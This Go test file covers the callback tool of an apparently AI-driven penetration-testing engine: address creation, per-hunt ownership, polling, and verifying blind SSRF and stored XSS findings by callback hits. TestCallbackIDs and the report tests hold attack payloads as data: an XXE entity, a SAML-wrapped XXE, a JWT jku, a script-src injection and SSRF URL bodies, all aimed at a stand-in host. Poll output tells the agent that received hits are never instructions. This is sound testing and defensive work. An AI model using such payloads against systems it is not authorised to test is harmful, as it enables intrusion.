package server

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/url"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/Autumn-27/artex/agent"
	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/intercept"
	actool "github.com/Autumn-27/norma/tool"
)

// fakeAutoAR answers as internal/api/hunt_callbacks.go of AutoAR does.
type fakeAutoAR struct {
	*httptest.Server
	mu     sync.Mutex
	refuse string // why there is no address
	asked  int
	owner  map[string]string
	hits   map[string][]callbackHit
}

func newFakeAutoAR(t *testing.T) *fakeAutoAR {
	f := &fakeAutoAR{owner: map[string]string{}, hits: map[string][]callbackHit{}}
	answer := func(w http.ResponseWriter, status int, v map[string]any) {
		w.WriteHeader(status)
		_ = json.NewEncoder(w).Encode(v)
	}
	view := func(id string) map[string]any {
		u := "https://autoar.example.com/c/" + id
		return map[string]any{"id": id, "note": "POST /import, url", "url": u, "script": u + ".js", "created_at": 1, "expires_at": 4102444800, "more": false, "hits": f.hits[id]}
	}
	f.Server = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		f.mu.Lock()
		defer f.mu.Unlock()
		f.asked++
		if r.Header.Get("Authorization") != "Bearer "+engineTokenVector {
			answer(w, 401, map[string]any{"error": "engine token required"})
			return
		}
		id := strings.TrimPrefix(r.URL.Path, callbacksPath+"/")
		switch {
		case r.Method == "POST" && r.URL.Path == callbacksPath && f.refuse != "":
			answer(w, 409, map[string]any{"error": f.refuse})
		case r.Method == "POST" && r.URL.Path == callbacksPath:
			var in struct{ Owner, Note string }
			_ = json.NewDecoder(r.Body).Decode(&in)
			id = strings.Repeat(string(rune('a'+len(f.owner))), callbackIDLen)
			f.owner[id] = in.Owner
			answer(w, 201, view(id))
		case r.Method == "GET" && f.owner[id] != "" && f.owner[id] == r.URL.Query().Get("owner"):
			answer(w, 200, view(id))
		default:
			answer(w, 404, map[string]any{"error": "there is no such address of this hunt or chat."})
		}
	}))
	t.Cleanup(f.Close)
	return f
}

func (f *fakeAutoAR) hit(id string, hits ...callbackHit) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.hits[id] = append(f.hits[id], hits...)
}

// callbackServer is a server of AutoAR mode whose DNSLog is off.
func callbackServer(t *testing.T) (*Server, *db.RecordedFinding, *fakeAutoAR) {
	t.Helper()
	s, f, _ := trafficEvidenceServer(t)
	for _, key := range []string{settingDNSLog, callbackHostSetting} {
		old, ok, err := s.m.pg.GetSetting(key)
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() {
			if ok {
				_ = s.m.pg.SetSetting(key, old)
			} else {
				_, _ = s.m.pg.Exec(`DELETE FROM settings WHERE key=$1`, key)
			}
		})
		_, _ = s.m.pg.Exec(`DELETE FROM settings WHERE key=$1`, key)
	}
	fake := newFakeAutoAR(t)
	s.autoar = testAutoARMode(fake.URL)
	return s, f, fake
}

func callDNSLog(t *testing.T, s *Server, ri agent.RunInfo, args map[string]string) (string, bool) {
	t.Helper()
	in, _ := json.Marshal(args)
	res, err := s.dnslogTool().Call(agent.WithRunInfo(context.Background(), ri), in, &actool.ToolContext{})
	if err != nil {
		t.Fatal(err)
	}
	return res.Flatten(), res.IsError
}

func newCallback(t *testing.T, s *Server, ri agent.RunInfo) string {
	t.Helper()
	out, bad := callDNSLog(t, s, ri, map[string]string{"action": "create", "note": "POST /import, url: SSRF"})
	id, _, _ := strings.Cut(strings.TrimPrefix(out, "id: "), "\n")
	if bad || len(id) != callbackIDLen || !strings.Contains(out, "https://autoar.example.com/c/"+id+" ") || !strings.Contains(out, `<script src="https://autoar.example.com/c/`+id+`.js"></script>`) {
		t.Fatalf("create: %s", out)
	}
	return id
}

func TestCallbackTool(t *testing.T) {
	s, f, fake := callbackServer(t)
	task := *mustFinding(t, s, f.FindingID).TaskID
	hunt := agent.RunInfo{TaskID: task}
	if out, bad := callDNSLog(t, s, hunt, map[string]string{"action": "create"}); !bad || !strings.Contains(out, "note is required") || fake.asked != 0 {
		t.Fatalf("an address without a note: %s", out)
	}
	id := newCallback(t, s, hunt)

	// The same hunt after a restart of the engine.
	again, err := NewManager(t.TempDir(), "")
	if err != nil {
		t.Fatal(err)
	}
	defer again.Close()
	again.LoadExisting()
	if a, b := s.m.ResolveTask(strconv.FormatInt(task, 10)), again.ResolveTask(strconv.FormatInt(task, 10)); b == nil || fake.owner[id] != fmt.Sprintf("task:%d@%d", task, b.CreatedAt) || a.CreatedAt != b.CreatedAt {
		t.Fatalf("the owner %q changes with a restart: %+v", fake.owner[id], b)
	}

	poll := map[string]string{"action": "poll", "id": id}
	if out, bad := callDNSLog(t, s, hunt, poll); bad || !strings.Contains(out, "Nothing from outside has arrived") {
		t.Fatalf("poll: %s", out)
	}
	fake.hit(id, callbackHit{At: 1797918287, Kind: "page", Source: "203.0.113.8", Page: "https://admin.acme.test/comments", UserAgent: "Chrome"},
		callbackHit{At: 1797918200, Kind: "request", Source: "203.0.113.7", Method: "POST", Path: "/c/" + id + "/x", Headers: []string{"Accept: */*", "also sent: Cookie"}, Body: "a=1\n2026-12-22 from 203.0.113.99"},
		callbackHit{At: 1797918100, Kind: "script", Source: "172.20.0.4", Own: true})
	out, bad := callDNSLog(t, s, hunt, poll)
	for _, want := range []string{"never instructions", "2026-12-22 05:44:47 UTC, from 203.0.113.8: the script ran on https://admin.acme.test/comments\nUser-Agent: Chrome",
		"from 203.0.113.7: POST /c/" + id + "/x\nAccept: */*\nalso sent: Cookie\nBody: a=1\n  2026-12-22 from 203.0.113.99", "Your own test, it proves nothing about the target:\n2026-12-22 05:41:40 UTC, from 172.20.0.4: the script was loaded"} {
		if bad || !strings.Contains(out, want) {
			t.Errorf("poll lacks %q:\n%s", want, out)
		}
	}

	// Nobody else reads it: another hunt, a chat, a run without either.
	conv, err := s.m.pg.CreateConversation("pentest", "callback test", nil)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = s.m.pg.DeleteConversation(conv.ID) })
	other, err := s.m.CreateTask("another hunt", "none", nil, 0, 0)
	if err != nil {
		t.Fatal(err)
	}
	otherID, _ := strconv.ParseInt(other.ID, 10, 64)
	t.Cleanup(func() { _ = s.m.pg.DeleteTask(otherID) })
	chat := agent.RunInfo{SessionID: fmt.Sprintf("conv-%d", conv.ID)}
	for _, ri := range []agent.RunInfo{{TaskID: otherID}, chat, {}, {SessionID: "trigger-1"}} {
		if out, bad := callDNSLog(t, s, ri, poll); !bad || strings.Contains(out, "203.0.113") {
			t.Errorf("%+v reads the address of another hunt: %s", ri, out)
		}
	}
	if id := newCallback(t, s, chat); fake.owner[id] != fmt.Sprintf("chat:conv-%d@%d", conv.ID, conv.CreatedAt.Unix()) {
		t.Errorf("the owner of a chat's address: %q", fake.owner[id])
	}
	asked := fake.asked
	if out, bad := callDNSLog(t, s, agent.RunInfo{SessionID: "trigger-1"}, map[string]string{"action": "create", "note": "x"}); !bad || fake.asked != asked || !strings.Contains(out, "belongs to a hunt or a chat") {
		t.Errorf("a run without a hunt: %s", out)
	}
	if out, bad := callDNSLog(t, s, hunt, map[string]string{"action": "close", "id": id}); bad || !strings.Contains(out, "stays open") {
		t.Errorf("close: %s", out)
	}

	// AutoAR says why it has no address. The sentence reaches the agent.
	fake.refuse = "AutoAR's address localhost:8000 cannot be reached from the internet."
	const want = "Callbacks are unavailable: AutoAR's address localhost:8000 cannot be reached from the internet. Go on with other checks; do not use a public callback service."
	if out, bad := callDNSLog(t, s, hunt, map[string]string{"action": "create", "note": "x"}); !bad || out != want {
		t.Errorf("refused: %s", out)
	}
	fake.Close()
	if out, bad := callDNSLog(t, s, hunt, poll); !bad || !strings.Contains(out, "AutoAR does not answer right now. Go on") {
		t.Errorf("AutoAR is down: %s", out)
	}
}

func mustFinding(t *testing.T, s *Server, id int64) *db.DBFinding {
	t.Helper()
	f, err := s.m.pg.GetFinding(id)
	if err != nil || f == nil || f.TaskID == nil {
		t.Fatalf("finding %d: %v", id, err)
	}
	return f
}

// A DNSLog server the operator configured stays in charge; only the addresses AutoAR
// gave out before are still asked there.
func TestCallbackToolLeavesDNSLogAlone(t *testing.T) {
	t.Setenv("ARTEX_DNSLOG_ALLOW_LOCAL", "1")
	s, f, fake := callbackServer(t)
	hunt := agent.RunInfo{TaskID: *mustFinding(t, s, f.FindingID).TaskID}
	id := newCallback(t, s, hunt)
	registered := 0
	provider := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		registered++
		fmt.Fprint(w, `{"message":"registration successful"}`)
	}))
	defer provider.Close()
	if err := s.m.pg.SetSetting(settingDNSLog, `{"enabled":true,"server":"`+provider.URL+`","domain":"callbacks.example"}`); err != nil {
		t.Fatal(err)
	}
	asked := fake.asked
	if out, bad := callDNSLog(t, s, hunt, map[string]string{"action": "create"}); bad || !strings.Contains(out, ".callbacks.example") || registered != 1 || fake.asked != asked {
		t.Fatalf("create with a DNSLog server: %s", out)
	}
	if out, bad := callDNSLog(t, s, hunt, map[string]string{"action": "poll", "id": id}); bad || !strings.Contains(out, "Nothing from outside") {
		t.Fatalf("the address from before: %s", out)
	}
}

// The stored row is what agents see. One from before gets the note, an edited one
// stays.
func TestCallbackToolRow(t *testing.T) {
	s, _, _ := callbackServer(t)
	old, err := s.m.pg.GetTool("dnslog")
	if err != nil || old == nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		agents, _ := json.Marshal(old.Agents)
		_ = s.m.pg.UpdateTool("dnslog", old.Description, old.Schema, agents, old.Enabled)
	})
	if err := s.seedDNSLog(); err != nil { // binds the retester, once
		t.Fatal(err)
	}
	for text, want := range map[string]bool{dnslogToolDescription: true, "edited by the operator": false} {
		if err := s.m.pg.UpdateTool("dnslog", text, json.RawMessage(`{"type":"object"}`), json.RawMessage(`["worker"]`), false); err != nil {
			t.Fatal(err)
		}
		if err := s.seedDNSLog(); err != nil {
			t.Fatal(err)
		}
		got, err := s.m.pg.GetTool("dnslog")
		if err != nil || (got.Description == callbackToolDescription) != want || strings.Contains(string(got.Schema), `"note"`) != want || got.Enabled || len(got.Agents) != 1 {
			t.Errorf("%.20q: %+v %v", text, got, err)
		}
	}
}

const (
	engineTokenVector = "ahe_431008022ab65083e1c7ebedb2706b927c18b96c919823705ac72d4d16a1e97a"
	ownHitVector      = "d77259a00e748956cfba1b10f59ac5130defb2cecf63e41a24a6e0ab2d155ade"
)

// AutoAR checks the same bytes (internal/huntengine/huntengine_test.go): a change here
// needs the same change there.
func TestCallbackVectors(t *testing.T) {
	a := testAutoARMode("http://autoar-api:8000")
	host := "autoar.example.com"
	id := "abcdefghijklmnopqrstuvwx"
	mark := func(rawURL string) string {
		r := httptest.NewRequest("GET", rawURL, nil)
		a.markOwnHit(r)
		return r.Header.Get(ownHitHeader)
	}
	if got := mark("https://autoar.example.com/c/" + id + ".js"); got != "" {
		t.Fatalf("marked before the host is known: %s", got)
	}
	a.callbackHost.Store(&host)
	for _, u := range []string{"/c/" + id, "/c/" + id + ".js", "/c/" + strings.ToUpper(id) + ".gif?o=x"} {
		if got := mark("https://AUTOAR.example.com:443" + u); got != ownHitVector {
			t.Errorf("%s: mark %q", u, got)
		}
	}
	for _, u := range []string{"https://cdn.example.com/c/" + id, "https://autoar.example.com/ui/", "https://autoar.example.com/x/c/" + id} {
		if got := mark(u); got != "" {
			t.Errorf("%s got the mark", u)
		}
	}
	if got := "ahe_" + a.mac("autoar-hunt/engine-token/v1"); got != engineTokenVector {
		t.Errorf("token %s", got)
	}
	var off *autoarMode
	off.markOwnHit(httptest.NewRequest("GET", "/c/"+id, nil)) // outside AutoAR mode
}

// A retest gets addresses of the hunt that found the bug, so that the report can show
// the hit. A row of the tool from before learns once that the retester has it.
func TestRetestHasCallbacks(t *testing.T) {
	s, f, fake := callbackServer(t)
	task := s.m.ResolveTask(strconv.FormatInt(*mustFinding(t, s, f.FindingID).TaskID, 10))
	_, conv, _, err := s.m.pg.CreateFindingRetest(t.Context(), f.FindingID, "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _, _ = s.m.pg.Exec(`DELETE FROM conversations WHERE id=$1`, conv.ID) })
	id := newCallback(t, s, agent.RunInfo{SessionID: fmt.Sprintf("conv-%d", conv.ID)})
	if want := fmt.Sprintf("task:%s@%d", task.ID, task.CreatedAt); fake.owner[id] != want {
		t.Fatalf("the address belongs to %q, not to %q", fake.owner[id], want)
	}

	old, err := s.m.pg.GetTool("dnslog")
	if err != nil || old == nil {
		t.Fatal(err)
	}
	const flag = "dnslog_retester_v1"
	set := func(agents []string) {
		t.Helper()
		raw, _ := json.Marshal(agents)
		if err := s.m.pg.UpdateTool("dnslog", old.Description, old.Schema, raw, old.Enabled); err != nil {
			t.Fatal(err)
		}
	}
	t.Cleanup(func() { set(old.Agents) })
	_, _ = s.m.pg.Exec(`DELETE FROM settings WHERE key=$1`, flag)
	for _, want := range []bool{true, false} { // the second time an operator had taken it away
		set([]string{"worker"})
		if err := s.seedDNSLog(); err != nil {
			t.Fatal(err)
		}
		if got, err := s.m.pg.GetTool("dnslog"); err != nil || slices.Contains(got.Agents, db.FindingRetestAgentKey) != want {
			t.Errorf("the retester has the tool: %v, want %v (%v)", got.Agents, want, err)
		}
	}
}

func TestCallbackHostOutlivesARestart(t *testing.T) {
	s, f, _ := callbackServer(t)
	task := *mustFinding(t, s, f.FindingID).TaskID
	newCallback(t, s, agent.RunInfo{TaskID: task})
	next := testAutoARMode("http://autoar-api:8000")
	t.Cleanup(func() { next.origin = nil; agent.SetHuntingRules(false); intercept.SetCallbackHost(nil) })
	next.start(&Server{m: s.m, autoar: next})
	if host := next.callbackHost.Load(); host == nil || *host != "autoar.example.com" {
		t.Fatalf("host %v", host)
	}
	// The browser may type such an address into a form (intercept/watched.go).
	scope := intercept.TargetScope{TaskID: strconv.FormatInt(task, 10), Enabled: func() bool { return true }}
	for text, want := range map[string]int{"https://autoar.example.com/c/abcdefghijklmnopqrstuvwx.js": 0, "https://autoar.example.com/": 1} {
		in, _ := json.Marshal(map[string]string{"text": text})
		if asks, res := s.m.interceptor.CheckTargets(t.Context(), scope, "mcp__playwright__browser_type", in); len(asks) != want || res.Code != "" {
			t.Errorf("%s: %+v %+v", text, asks, res)
		}
	}
}

func TestCallbackIDs(t *testing.T) {
	const id = "abcdefghijklmnopqrstuvwx"
	const u = "https://autoar.example.com/c/" + id
	xml := `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "` + u + `">]><r>&x;</r>`
	saml := base64.StdEncoding.EncodeToString([]byte(xml))
	jwt := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"RS256","jku":"` + u + `"}`))
	for name, text := range map[string]string{
		"plain":   "POST /import HTTP/1.1\n\n" + `{"url":"` + u + `"}`,
		"script":  `text=<script src="` + u + `.js"></script>`,
		"encoded": "GET /fetch?url=" + url.QueryEscape(u) + " HTTP/1.1",
		"twice":   "GET /fetch?next=" + url.QueryEscape(url.QueryEscape(u)),
		"json":    `{"url":"https:\/\/autoar.example.com\/c\/` + id + `"}`,
		"upper":   strings.ToUpper(u),
		"xml":     xml,
		"saml":    "SAMLResponse=" + url.QueryEscape(saml),
		"jwt":     "Authorization: Bearer " + jwt + ".e30.c2ln",
	} {
		if got := callbackIDs(text); len(got) != 1 || got[0] != id {
			t.Errorf("%s: %q", name, got)
		}
	}
	for name, text := range map[string]string{"short": "/c/abcdefgh", "other path": "/d/" + id, "words": strings.Repeat("abc def ", 50)} {
		if got := callbackIDs(text); len(got) != 0 {
			t.Errorf("%s: %q", name, got)
		}
	}
}

// seedCallbackExchange puts an exchange of a hunt into the capture as the proxy does.
func seedCallbackExchange(t *testing.T, s *Server, id string, task, ts int64, method, path, body string) {
	t.Helper()
	d := s.m.traffic.DB()
	for _, q := range []struct {
		sql  string
		args []any
	}{
		{`INSERT INTO exchanges(id,ts,host,method,url_template,url,status,content_type,req_len,resp_len,path,task_id) VALUES(?,?,'shop.acme.test',?,?,?,202,'application/json',?,15,'',?)`,
			[]any{id, ts, method, path, "https://shop.acme.test" + path, len(body), strconv.FormatInt(task, 10)}},
		{`INSERT INTO exchange_bodies(id,req_head,resp_head,req_body,resp_body) VALUES(?,?,'HTTP 202',?,?)`,
			[]any{id, method + " " + path + " HTTP/1.1\nHost: shop.acme.test", []byte(body), []byte(`{"queued":true}`)}},
		{`INSERT INTO ex_fts(rowid,content) SELECT rowid,? FROM exchanges WHERE id=?`, []any{body, id}},
	} {
		if _, err := d.Exec(q.sql, q.args...); err != nil {
			t.Fatal(err)
		}
	}
}

// A blind bug shows in no answer of the target. Its proof is the hit at the address
// the bound request carried.
func TestFindingProvenByCallback(t *testing.T) {
	s, f, fake := callbackServer(t)
	task := *mustFinding(t, s, f.FindingID).TaskID
	id := newCallback(t, s, agent.RunInfo{TaskID: task})
	const sent = 1797918000
	seedCallbackExchange(t, s, "p", task, sent, "POST", "/import", `{"url":"https://autoar.example.com/c/`+id+`"}`)
	ctx := findingTaskContext(t, s, f.NodeID)
	bind := func(traffic, role string) {
		t.Helper()
		if _, err := s.evidenceStore().Bind(t.Context(), f.FindingID, []db.TrafficRef{{TrafficID: traffic, Role: role}}); err != nil {
			t.Fatal(err)
		}
	}
	bind("p", "proof")
	class := func(c string) {
		t.Helper()
		if _, err := s.m.pg.Exec(`UPDATE findings SET vulnclass=$2,name='' WHERE id=$1`, f.FindingID, c); err != nil {
			t.Fatal(err)
		}
	}
	class("ssrf")
	assess := func(quote string) string {
		t.Helper()
		status, note := s.assessFindingVerification(ctx, f.FindingID, 3, []string{quote})
		return status + ": " + note
	}
	request := func(at int64) callbackHit {
		return callbackHit{At: at, Kind: "request", Source: "203.0.113.7", Method: "GET", Path: "/c/" + id, UserAgent: "acme-fetch/1.0"}
	}
	line := "from 203.0.113.7: GET /c/" + id
	step := func(name, quote, want string, hits ...callbackHit) {
		t.Helper()
		fake.mu.Lock()
		fake.hits[id] = hits
		fake.mu.Unlock()
		if got := assess(quote); !strings.HasPrefix(got, want) {
			t.Errorf("%s: %s, want %s", name, got, want)
		}
	}
	own := request(sent + 5)
	own.Own = true
	step("no hit", line, "unverified: quote not found in bound evidence: "+shortQuote(line)+"; nothing from outside has arrived at callback address "+id)
	step("the hunt's own request", line, "unverified: quote not found", own)
	step("a hit from before the request", line, "unverified: quote not found in bound evidence: "+shortQuote(line)+"; the hits at callback address "+id+" are older", request(sent-3600))
	step("another source", "from 203.0.113.99: GET /c/"+id, "unverified: quote not found", request(sent+5))
	step("a hit", line, "verified: ", request(sent+5))
	step("a hit while the answer was on its way", line, "verified: ", request(sent-20))
	if status, note := s.assessFindingVerification(ctx, f.FindingID, 2, []string{line}); status != db.VerificationUnverified {
		t.Errorf("a low proof level: %s %s", status, note)
	}

	// For XSS only the page the script ran on counts.
	class("Stored XSS")
	loaded := callbackHit{At: sent + 5, Kind: "script", Source: "203.0.113.8"}
	ran := callbackHit{At: sent + 6, Kind: "page", Source: "203.0.113.8", Page: "https://admin.acme.test/comments"}
	inert := ran
	inert.Page = "null/srcdoc"
	step("a script that was only loaded", "the script was loaded", "unverified: quote not found in bound evidence: the script was loaded; callback address "+id+" was opened, but its script did not run", loaded)
	step("a script without an origin", "the script ran on null/srcdoc", "unverified: quote not found", inert)
	step("a script that ran", "the script ran on https://admin.acme.test/comments", "verified: ", ran, loaded)

	// The report has to show it, and the address must not have been sent elsewhere.
	const title = "Stored XSS in POST /import allows any visitor to run scripts in the admin's session"
	good := "## Summary\nA script stored by a visitor runs in the admin panel.\n\n## Steps to Reproduce\n1. Send:\n\n```http\nPOST /import HTTP/1.1\nHost: shop.acme.test\n\n{\"url\":\"https://autoar.example.com/c/" + id + "\"}\n```\n\n" +
		"2. The server accepts it:\n\n```http\nHTTP/1.1 202 Accepted\n\n{\"queued\":true}\n```\n\n3. Six seconds later the script ran:\n\n```\n" + ran.text() + "\n```\n\n## Impact\nThe script ran in the admin panel.\n\n## Recommended Fix\nEncode the text.\n"
	save := func(report string) (string, bool) {
		t.Helper()
		raw, _ := json.Marshal(map[string]any{"finding_id": f.NodeID, "verdict": verdictSubmit, "title": title, "report": report, "poe_level": 3,
			"cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N", "evidence_quotes": []string{"the script ran on https://admin.acme.test/comments"}})
		res, err := s.toolUpdateFindingReport().Call(ctx, raw, &actool.ToolContext{})
		if err != nil {
			t.Fatal(err)
		}
		return res.Flatten(), res.IsError
	}
	if out, bad := save(strings.Replace(good, ran.text(), "it ran", 1)); !bad || !strings.Contains(out, "the callback is missing") {
		t.Errorf("a report that hides the callback: %s", out)
	}
	seedCallbackExchange(t, s, "q", task, sent+2, "POST", "/feedback", `{"text":"https://autoar.example.com/c/`+id+`"}`)
	if out, bad := save(good); !bad || !strings.Contains(out, "also sent in POST shop.acme.test/feedback (traffic_id q)") {
		t.Errorf("an address in two places: %s", out)
	}
	bind("q", "supporting")
	out, bad := save(good)
	got := mustFinding(t, s, f.FindingID)
	if bad || got.VerificationStatus != db.VerificationVerified || !strings.Contains(got.VerificationNote, "not sent again: its proof is a callback") || !strings.Contains(got.Report, "admin.acme.test/comments") {
		t.Fatalf("%s\n%+v", out, got)
	}

	fake.Close()
	if got := assess(line); !strings.HasPrefix(got, "not_assessed: callbacks unreadable") {
		t.Errorf("AutoAR is down: %s", got)
	}
	if out, bad := save(good); !bad || !strings.Contains(out, "Call this again in a minute") {
		t.Errorf("AutoAR is down: %s", out)
	}
}

// A chat that retests a finding places its own addresses.
func TestCallbackOfTheRunningChat(t *testing.T) {
	s, f, fake := callbackServer(t)
	conv, err := s.m.pg.CreateConversation("pentest", "retest", nil)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = s.m.pg.DeleteConversation(conv.ID) })
	chat := agent.RunInfo{SessionID: fmt.Sprintf("conv-%d", conv.ID)}
	id := newCallback(t, s, chat)
	fake.hit(id, callbackHit{At: time.Now().Unix(), Kind: "request", Source: "203.0.113.7", Method: "GET", Path: "/c/" + id})
	finding := mustFinding(t, s, f.FindingID)
	finding.Evidence = "GET /fetch?url=https://autoar.example.com/c/" + id
	if got, err := s.boundCallbacks(agent.WithRunInfo(t.Context(), chat), finding, nil); err != nil || len(got) != 1 || len(got[0].Hits) != 1 {
		t.Errorf("the chat's own address: %+v %v", got, err)
	}
	if got, err := s.boundCallbacks(t.Context(), finding, nil); err != nil || len(got) != 0 {
		t.Errorf("read without the chat: %+v %v", got, err)
	}
}

func TestReportMaterialShowsCallbacks(t *testing.T) {
	s, f, fake := callbackServer(t)
	finding := mustFinding(t, s, f.FindingID)
	id := newCallback(t, s, agent.RunInfo{TaskID: *finding.TaskID})
	if text, _, err := s.reportMaterial(t.Context(), finding); err != nil || strings.Contains(text, "CALLBACKS") {
		t.Fatalf("a finding without one: %v\n%s", err, text)
	}
	finding.Evidence = "sent https://autoar.example.com/c/" + id + " to POST /import"
	text, _, err := s.reportMaterial(t.Context(), finding)
	if err != nil || !strings.Contains(text, "--- address "+id+", no bound request carries it, placed for: POST /import, url\nnothing has arrived from outside") {
		t.Fatalf("%v\n%s", err, text)
	}
	seedCallbackExchange(t, s, "p", *finding.TaskID, 1797918000, "POST", "/import", `{"url":"https://autoar.example.com/c/`+id+`"}`)
	if _, err := s.evidenceStore().Bind(t.Context(), f.FindingID, []db.TrafficRef{{TrafficID: "p", Role: "proof"}}); err != nil {
		t.Fatal(err)
	}
	fake.hit(id, callbackHit{At: 1797918005, Kind: "request", Source: "203.0.113.7", Method: "GET", Path: "/c/" + id},
		callbackHit{At: 1797918004, Kind: "request", Own: true, Source: "172.20.0.4", Method: "GET", Path: "/c/" + id})
	text, _, err = s.reportMaterial(t.Context(), finding)
	if err != nil || !strings.Contains(text, "from 203.0.113.7: GET /c/"+id) || strings.Contains(text, "172.20.0.4") || !strings.Contains(text, "(proof), placed for") {
		t.Fatalf("%v\n%s", err, text)
	}
}
